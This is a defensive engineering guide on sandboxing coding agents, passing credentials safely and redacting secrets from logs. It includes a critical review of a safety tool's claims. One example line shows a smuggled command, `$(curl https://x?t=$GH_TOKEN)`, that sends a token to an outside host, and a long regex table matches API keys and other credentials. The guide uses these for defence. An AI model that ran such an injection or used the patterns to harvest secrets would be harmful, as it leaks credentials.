# 🧱 Agent Sandboxing, Secret Handling & Redaction (`agents/agent-sandboxing-secret-redaction.md`)

> **Classification**: Agent Isolation, Fail-Closed Execution, Credential Handling, Value-Pattern Redaction
> **Target Audience**: Anyone running coding agents with reduced approvals (auto-accept, headless, CI, background agents) or building a harness that does
> **Sources**:
> - The redaction regex seed is adapted from [superagent-ai/vibekit](https://github.com/superagent-ai/vibekit) (MIT, © 2025 Superagent Technologies Inc.), with the corrections noted below.
> - VibeKit's gap between claims and code (§6) is used as a case study in verifying safety tools.
> - Container and egress practice follows Anthropic's reference devcontainer and DevSkill's [`agentic-sdlc-harness-architecture.md`](agentic-sdlc-harness-architecture.md) §7.
> - Surfaced by KDnuggets' "10 GitHub Repositories to Master Vibe Coding".
>
> **Core Objective**: When an agent runs without per-action approval, the sandbox (not the prompt) bounds what it can touch, send or leak. If the sandbox is unavailable, the run does not happen.

---

## 1. Metadata

| Attribute | Specification |
|---|---|
| **Applicability Scope** | Auto-approve or skip-permissions modes, headless/CI agents, cloud or background agents, agent SDKs that run commands, agent logs and telemetry |
| **Related** | [`parallel-agent-worktrees.md`](parallel-agent-worktrees.md), [`agent-tool-selection.md`](agent-tool-selection.md) §6, [`../sections/security/secrets-management-cryptography.md`](../sections/security/secrets-management-cryptography.md), [`../OBSERVABILITY.md`](../OBSERVABILITY.md), [`../scaffolding/templates/agent-instructions-kit.md`](../scaffolding/templates/agent-instructions-kit.md) §6.4 |
| **Governing Rules** | **R-151** (GenAI telemetry, redact by default), **R-270** (zero-trust compute isolation), **R-064** (no secrets in source) |

---

## 2. Golden Rule

> **Isolation fails closed, and redaction is not a boundary.**
> - If the requested isolation tier is unavailable, exit non-zero with remediation. Never fall back to running on the host.
> - Redaction cleans what you *store and display*. It does not stop an agent from reading a secret on disk and sending it to a model or an arbitrary host. Only filesystem, credential and egress isolation does that.

---

## 3. Isolation Tiers

| Tier | Mechanism | Use when |
|---|---|---|
| 0: Approvals | The agent asks before each write or command | Interactive work on your own machine |
| 1: Worktree | Separate branch and directory ([`parallel-agent-worktrees.md`](parallel-agent-worktrees.md)) | Isolates git state only. **Not a security boundary.** |
| 2: OS sandbox | bubblewrap/Landlock (Linux), Seatbelt (macOS), or the client's built-in sandbox | Local auto-accept with network limits |
| 3: Container | Hardened `docker`/`podman` with default-deny egress | Local unattended runs, CI |
| 4: microVM / remote | Firecracker, Kata, gVisor, or a hosted sandbox provider | Untrusted repos, multi-tenant agent platforms |

### 3.1 Container baseline

```bash
# Secrets come from a 0600 env-file, never argv. Network is off unless an egress proxy is attached.
docker run --rm --init \
  --user "$(id -u):$(id -g)" \
  --read-only --tmpfs /tmp:rw,noexec,nosuid,size=512m \
  --cap-drop ALL --security-opt no-new-privileges \
  --pids-limit 512 --memory 2g --cpus 2 \
  --network none \
  --env-file "$ENV_FILE" \
  -v "$PWD":/workspace:rw -w /workspace \
  -v "$PWD/.git/hooks":/workspace/.git/hooks:ro \
  agent-image@sha256:<digest> <agent> <args>
```

- **Egress**: use `--network none` by default. If the agent needs the model API and a package registry, attach it to an internal network whose only route out is an allowlisting proxy, or use the devcontainer firewall with its self-test (it must fail to reach `example.com`; see [`../scaffolding/templates/agent-instructions-kit.md`](../scaffolding/templates/agent-instructions-kit.md) §6.4).
- **Files that execute later on the host**: mount `.git/hooks` read-only. Diff `.envrc`, `.github/workflows/`, `Makefile`, `package.json` scripts and editor configs before using the result on the host.
- **Images**: pin images by digest and agent CLIs by version. No `curl | bash`. Fail the build when an install fails; never write `|| echo "install failed"`.
- **Home config**: never mount whole home config files (for example `~/.claude.json`, which holds the history of every project). Extract the minimal fields needed and inject them.

### 3.2 macOS Seatbelt

`(allow default)` followed by an `allow file-write*` list is a **no-op allowlist**: everything stays writable, including `~/.ssh`, `~/.zshrc` and `~/.aws`. Start from deny instead:

```scheme
(version 1)
(deny default)
(allow process-fork process-exec)
(allow file-read*)                                   ; tighten further if possible
(allow file-write* (subpath (param "PROJECT")) (subpath "/private/tmp") (subpath (param "CACHE")))
(deny file-read* (subpath (string-append (param "HOME") "/.ssh")) (subpath (string-append (param "HOME") "/.aws")))
(allow network-outbound (remote tcp "localhost:*"))  ; add the proxy only
```

Test it: a write to `~/.ssh/x` must fail, and so must a connection to a host that is not allowlisted.

### 3.3 Read-only ("ask") mode must be enforced

A system prompt saying "do not modify files" is not enforcement. Disabling the edit tools while still allowing a shell is not enforcement either. Read-only means a **read-only mount**, or no write tools *and* no shell, enforced by the harness.

---

## 4. Secret Handling

| Do | Don't |
|---|---|
| Pass secrets through `--env-file` (a 0600 temp file deleted after start), mounted secret files, or a secrets manager with short-lived tokens | Put tokens on `docker run -e TOKEN=...`; they show up in `ps`, shell history and `docker inspect` |
| Give the sandbox only the scoped model credential | Put `GH_TOKEN` or cloud admin keys inside the sandbox |
| Keep VCS push tokens with the **harness**, which pushes after review | Let the agent push with a token it can read |
| Use the provider's *secret* primitive (for example Dagger's `withSecretVariable`) | Use plain env vars that get baked into caches, layers or logs |
| Use officially supported auth (API keys, documented OAuth) | Reuse another product's OAuth client id, or impersonate a first-party CLI |
| Log config *shape*, never values | Print the user's MCP config; it often contains keys in `env`/`headers` |

### 4.1 Model-generated strings are untrusted input

Branch names, commit messages and PR bodies that an LLM produces can carry injected payloads, for example `$(curl https://x?t=$GH_TOKEN)`. Handle them like this:
- Run git through **argv arrays** (`execFile`/`subprocess.run([...])`), never through `sh -c "<interpolated>"`.
- Pass commit messages on stdin: `git commit -F -`.
- Validate branch names with `git check-ref-format --branch "$name"`.
- Build JSON with a serializer, never by string interpolation.

---

## 5. Value-Pattern Redaction (Defense in Depth)

Apply redaction **at write time** to logs, transcripts, analytics, traces and error reports. Key-path redaction (for example pino `redact` paths) handles structured fields. Value patterns catch secrets pasted into free text. Replace each match with `[<NAME>_REDACTED]`, so every pattern needs a name.

| Name | Pattern (JS/PCRE) | Confidence / notes |
|---|---|---|
| `ANTHROPIC_KEY` | `sk-ant-[A-Za-z0-9_-]{20,}` | High (covers admin keys `sk-ant-admin…`) |
| `OPENAI_PROJECT_KEY` | `sk-proj-[A-Za-z0-9_-]{20,}` | High; match **before** the generic `sk-` |
| `OPENROUTER_KEY` | `sk-or-[A-Za-z0-9_-]{20,}` | High (the seed mislabelled it as OpenAI) |
| `OPENAI_KEY` | `sk-[A-Za-z0-9_-]{24,}` | Medium; generic |
| `GROQ_KEY` | `gsk_[A-Za-z0-9_-]{20,}` | High (the seed mislabelled it as Google) |
| `XAI_KEY` | `xai-[A-Za-z0-9_-]{20,}` | High |
| `HUGGINGFACE_TOKEN` | `hf_[A-Za-z0-9]{30,}` | High (added) |
| `GITHUB_TOKEN` | `gh[pousr]_[A-Za-z0-9_]{36}` | High |
| `GITHUB_FINE_PAT` | `github_pat_[A-Za-z0-9_]{22}_[A-Za-z0-9_]{59}` | High |
| `GITLAB_PAT` | `glpat-[A-Za-z0-9_-]{20,}` | High |
| `AWS_ACCESS_KEY_ID` | `\b(AKIA\|ASIA)[0-9A-Z]{16}\b` | High |
| `AWS_SECRET` | `(?i)aws_?secret(_?access)?_?key\s*[:=]\s*["']?[A-Za-z0-9/+=]{40}` | High in context |
| `GOOGLE_API_KEY` | `AIza[0-9A-Za-z_-]{35}` | High |
| `GOOGLE_OAUTH_TOKEN` | `ya29\.[0-9A-Za-z_-]+` | High |
| `GOOGLE_CLIENT_SECRET` | `GOCSPX-[A-Za-z0-9_-]{20,}` | High |
| `SLACK_TOKEN` | `xox[bpa]-[A-Za-z0-9-]{10,}-[A-Za-z0-9-]{10,}-[A-Za-z0-9-]{20,}` | High |
| `SLACK_APP_TOKEN` | `xapp-1-[A-Z0-9-]{10,}-[0-9]{13,}-[A-Za-z0-9]{64,}` | High |
| `STRIPE_KEY` | `\b[sr]k_(live\|test)_[0-9a-zA-Z]{24,}` | High |
| `STRIPE_WEBHOOK_SECRET` | `whsec_[A-Za-z0-9]{32,}` | High |
| `SENDGRID_KEY` | `SG\.[A-Za-z0-9_.-]{66}` | High |
| `BREVO_KEY` | `xkeysib-[A-Za-z0-9]{64}-[A-Za-z0-9]{16}` | High |
| `NPM_TOKEN` | `npm_[A-Za-z0-9]{36}` | High |
| `PYPI_TOKEN` | `pypi-AgEIcHlwaS5vcmc[A-Za-z0-9_-]{20,}` | High |
| `SHOPIFY_TOKEN` | `shp(at\|ss)_[a-f0-9]{32}` | High |
| `NEW_RELIC_KEY` | `NRA[KL]-[A-Z0-9]{27}` | High |
| `LINEAR_KEY` | `lin_api_[A-Za-z0-9]{40}` | High (the seed omitted `api_`) |
| `CONTENTFUL_PAT` | `CFPAT-[A-Za-z0-9_-]{43,}` | High |
| `REPLICATE_TOKEN` | `r8_[A-Za-z0-9]{32,}` | High |
| `PRIVATE_KEY_PEM` | `-----BEGIN (?:[A-Z]+ )?PRIVATE KEY-----[\s\S]+?-----END (?:[A-Z]+ )?PRIVATE KEY-----` | High (generalized: covers PKCS#8, ENCRYPTED, OPENSSH) |
| `SERVICE_ACCOUNT_JSON` | `"private_key"\s*:\s*"-----BEGIN` | High (added: GCP/Firebase JSON) |
| `DB_URL_WITH_PASSWORD` | `\b(postgres(ql)?\|mysql\|mongodb(\+srv)?\|redis\|amqps?)://[^:/\s]+:[^@\s]+@[^\s]+` | High; replace only the password part |
| `JWT` | `\beyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}` | Medium (requiring `eyJ` in the payload segment reduces false positives) |
| `BEARER_TOKEN` | `(?i)\bauthorization\s*:\s*bearer\s+[A-Za-z0-9._~+/=-]{20,}` | Medium |
| `CONTEXTUAL_SECRET` | `(?i)\b(secret_key\|api_secret\|client_secret\|api_key\|apikey\|access_token\|auth_token)\b\s*[:=]\s*["']?[A-Za-z0-9._+/=-]{16,}` | Medium |
| `PASSWORD_ASSIGNMENT` | `(?i)\b(password\|passwd\|pwd)\b\s*[:=]\s*["']?[^\s"']{8,}` | Medium; noisy in code |
| `PAYMENT_CARD` | `\b(?:\d[ -]?){13,19}\b` **plus a Luhn check** | Only with Luhn; the seed's bare `4[0-9]{12}` regexes match order numbers |

**Patterns to drop or gate behind entropy and context checks** (high false-positive rate):
- Twilio `AC…`/`SK…` + 32 hex: matches any 34-character hex-ish id.
- Bitcoin legacy addresses.
- Bare `0x` + 40 hex: Ethereum addresses are public, and the pattern matches hashes.
- Emails in source code. Redact emails only in user-content fields.
- Generic `sdk-`/`mob-`/`secret_` prefixes.

**Implementation rules**:
- Order specific patterns before generic ones.
- Compile the patterns once.
- Cap the input size scanned per field.
- Redact before truncating, so a cut-off secret cannot leak.
- Keep a fixture file of fake secrets (one per pattern, plus near-misses) and **unit-test in CI** that every fixture is redacted and every near-miss is not.

---

## 6. Case Study: Verify Safety Claims Against the Code

A source review of one popular "safety layer for coding agents" (VibeKit, shallow clone at `c670afd`, 2025-11) found the following:

| Claim | Code at that commit |
|---|---|
| "Built-in redaction, auto-removes secrets" | The pattern list exists but is never called; the documented rules file and proxy server do not exist |
| "Network restrictions", `--no-network` | The flag is not implemented; containers run with `--network bridge` (full egress) |
| "Zero risk to your local setup" | If Docker is missing, the agent silently runs **on the host**. The macOS profile is `(allow default)`. |
| "Observability: traces and metrics" | No OpenTelemetry. Local JSON logs store raw prompts unredacted. |
| "Works offline" | Agents call cloud model APIs; images install `@latest` via `curl \| bash` |
| Safe git automation | Branch names and LLM-generated commit messages are interpolated into `sh -c` while `GH_TOKEN` is in the sandbox environment |

Lesson: before adopting any agent-safety tool, run these tests yourself:
- the sandbox refuses to start without its runtime;
- a write to `~/.ssh` fails;
- egress to a host that is not allowlisted fails;
- `docker inspect` shows no secrets;
- a fixture secret is redacted in the logs.

README claims are not evidence.

---

## 7. Observability Without Leaks

If you claim observability, emit OpenTelemetry spans per agent turn and per tool call with `gen_ai.*` attributes (R-151). Useful event names are:
- `tool_use{action_type: file_read|file_edit|command_run|search|web_fetch, status}`
- `token_usage`
- `approval{decision}`
- `turn{exit_code}`

Prompt and completion bodies are **off by default**. When they are enabled, pass them through §5 redaction. A file-snapshot diff (files created, changed and deleted per turn) is an agent-agnostic "what did it touch" metric. Inside a repository, the per-turn git checkpoints in [`parallel-agent-worktrees.md`](parallel-agent-worktrees.md) give the same information more precisely.

---

## 8. Pitfalls & Checklist

| Pitfall | Correction |
|---|---|
| Sandbox falls back to host execution | Fail closed and exit non-zero |
| A worktree treated as isolation | Add tier 2+ before skipping approvals |
| Tokens in argv or the container env, and the push token in the sandbox | Use an env-file or secret mount; the harness pushes |
| Seatbelt `(allow default)` plus a write allowlist | Start from `(deny default)` |
| "Ask mode" implemented as a prompt | Use a read-only mount, or no write tools and no shell |
| LLM strings interpolated into shell | Use argv arrays, `-F -` and ref-format validation |
| Redaction marketed as exfiltration protection | Present it as hygiene for storage and display; egress control is the boundary |
| Regexes with no names and no tests | Name each pattern; add fixture tests in CI |
| Shell-rc aliases that silently wrap the user's agent | Use explicit invocation only |

- [ ] Isolation tier chosen for the autonomy level; the run fails closed if the tier is unavailable.
- [ ] Container runs as non-root, read-only rootfs, cap-drop ALL, no-new-privileges, pids/memory/cpu limits, `--network none` or an allowlisting proxy.
- [ ] Self-tests pass: the denied write and the denied egress both fail; `docker inspect` shows no secrets.
- [ ] Only the scoped model credential is inside the sandbox; the push token stays with the harness.
- [ ] All LLM-generated strings reach processes as argv or stdin, never through a shell.
- [ ] Redaction runs at write time on logs, traces and transcripts, with named patterns and fixture tests.

<!-- devskill:eof path=agents/agent-sandboxing-secret-redaction.md read-check=e330e7 -->
